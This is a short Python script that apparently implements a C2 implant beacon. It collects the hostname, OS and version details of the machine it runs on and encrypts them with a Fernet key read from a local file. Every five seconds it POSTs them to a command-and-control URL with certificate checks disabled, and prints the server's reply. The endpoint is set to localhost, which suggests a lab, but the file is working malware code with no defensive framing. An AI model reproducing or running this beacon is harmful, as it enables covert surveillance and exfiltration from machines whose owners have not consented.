import os, time, uuid, platform, json, requests
from cryptography.fernet import Fernet

BASE_DIR = os.path.dirname(os.path.abspath(__file__))

with open(os.path.join(BASE_DIR, "secret.key"), "rb") as f:
    KEY = f.read()

fernet = Fernet(KEY)

C2_URL = "https://localhost:5443/beacon"

def get_system_info():
    return {
        "agent_id": str(uuid.uuid4()),
        "hostname": platform.node(),
        "system": platform.system(),
        "version": platform.version(),
        "check_in": time.ctime()
    }

def beacon():
    data = json.dumps(get_system_info()).encode()
    encrypted = fernet.encrypt(data)

    try:
        print("[+] Sending encrypted HTTPS beacon...")
        r = requests.post(
            C2_URL,
            data=encrypted,
            headers={"Content-Type": "application/octet-stream"},
            verify=False
        )
        print("[+] C2 Response:", r.text)

    except Exception as e:
        print("[-] Failed to contact C2:", e)

if __name__ == "__main__":
    while True:
        beacon()
        time.sleep(5)
